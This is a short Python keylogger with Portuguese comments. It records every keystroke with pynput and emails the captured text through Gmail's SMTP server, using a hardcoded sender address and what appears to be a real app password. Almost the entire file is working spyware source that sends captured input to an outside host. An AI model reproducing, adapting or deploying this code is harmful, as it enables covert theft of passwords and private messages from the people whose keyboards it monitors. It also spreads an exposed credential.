from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#Configurações do email
EMAIL_ORIGEM = "testesprogramers@gmail.com"
EMAIL_DESTINO = "testesprogramers@gmail.com"
SENHA_EMAIL = "fklj sbuw kziy xliu"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo Keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar email", e)

        log = ""

#Agendar o envio a cada 60 segundos
Timer(120, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "[BACKSPACE]"
        elif key == keyboard.Key.esc:
            log += "[ESC]"
        else:
            pass

#inicia o keylogger e o envio autmoatico
with keyboard.Listener(on_press=on_press) as listener:
   enviar_email()
   listener.join()